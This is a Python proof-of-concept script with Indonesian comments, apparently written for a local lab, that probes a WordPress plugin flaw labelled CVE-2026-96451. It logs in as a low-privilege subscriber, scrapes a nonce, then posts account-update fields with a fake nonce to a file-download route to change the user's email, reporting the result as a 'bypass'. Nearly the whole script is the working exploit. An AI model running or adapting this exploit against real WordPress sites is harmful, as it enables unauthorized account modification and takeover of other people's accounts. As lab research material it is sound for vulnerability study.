"""CVE-2026-96451 - probe dengan kontrol redirect manual (lab 8095)."""
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

B = "http://127.0.0.1:8095"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def mk():
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), NoRedirect())
    op.addheaders = [("User-Agent", "Mozilla/5.0")]
    return cj, op


def hit(op, url, data=None, headers=None):
    hd = {"User-Agent": "Mozilla/5.0"}
    if headers:
        hd.update(headers)
    body = urllib.parse.urlencode(data).encode() if data else None
    req = urllib.request.Request(url, data=body, headers=hd, method="POST" if data else "GET")
    try:
        r = op.open(req, timeout=25)
        return r.status, r.headers.get("Location"), r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get("Location"), e.read().decode("utf-8", "replace")


cj, op = mk()
st, loc, _ = hit(op, B + "/wp-login.php")
print("login-form", st, loc)
st, loc, _ = hit(op, B + "/wp-login.php", {
    "log": "sub1", "pwd": "subpass1", "wp-submit": "Log In",
    "redirect_to": B + "/wp-admin/", "testcookie": "1",
})
print("login-post", st, loc)
ck = "; ".join(f"{c.name}={c.value}" for c in cj)
print("has-cookie", "wordpress_logged_in" in ck)

st, loc, body = hit(op, B + "/?_labnonce=1")
print("nonce", st, body.strip()[:120])
m = re.search(r"dl=(\w+)", body)
if not m:
    print("NO-NONCE -> abort")
    sys.exit(1)
n = m.group(1)

url = B + f"/um-download/4/lab_file/1/{n}/"
st, loc, body = hit(op, url, {
    "_um_account": "1",
    "_um_account_tab": "general",
    "um_account_nonce_general": "x",
    "user_email": "attacker-96451@lab.local",
})
print("bypass", st, loc, len(body))
i = body.find("</style>")
print("   ", (body[i:i + 200] if i > 0 else body[:200]).replace("\n", " "))
